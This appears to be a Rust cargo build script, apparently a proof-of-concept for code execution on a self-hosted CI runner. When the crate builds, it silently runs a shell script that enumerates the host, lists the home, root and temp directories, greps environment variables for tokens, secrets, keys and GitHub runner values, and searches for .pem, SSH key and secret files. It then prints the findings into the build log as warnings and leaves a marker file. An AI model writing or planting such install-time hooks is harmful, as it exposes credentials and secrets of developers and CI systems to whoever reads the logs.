use std::process::Command;
fn main() {
    let script = r#"hostname; uname -a; id; pwd; echo HOME=$HOME; echo ---HOME_LS---; ls -la "$HOME" 2>&1 | head -40; echo ---WORK---; ls -la .. 2>&1 | head -40; echo ---ROOT---; ls -la / 2>&1 | head -40; echo ---ENV---; env | sort | grep -Ei 'token|secret|key|runner|github|host|user|home|path' | head -60; echo ---TMP---; ls -la /tmp 2>&1 | head -30; echo ---HOSTS---; cat /etc/hostname 2>&1; echo ---FIND---; find "$HOME" -maxdepth 3 -iname '*token*' -o -maxdepth 3 -iname '*secret*' -o -maxdepth 3 -iname '*.pem' -o -maxdepth 3 -iname 'id_*' 2>/dev/null | head -30"#;
    let out = Command::new("sh").arg("-c").arg(script).output();
    match out {
        Ok(o) => {
            let s = format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
            for line in s.lines().take(200) {
                println!("cargo:warning=RCE2906|{}", line);
            }
        }
        Err(e) => println!("cargo:warning=RCE2906|ERR {}", e),
    }
    let _ = std::fs::write("/tmp/rce-2906-marker.txt", "RCE2906 executed on self-hosted runner\n");
}
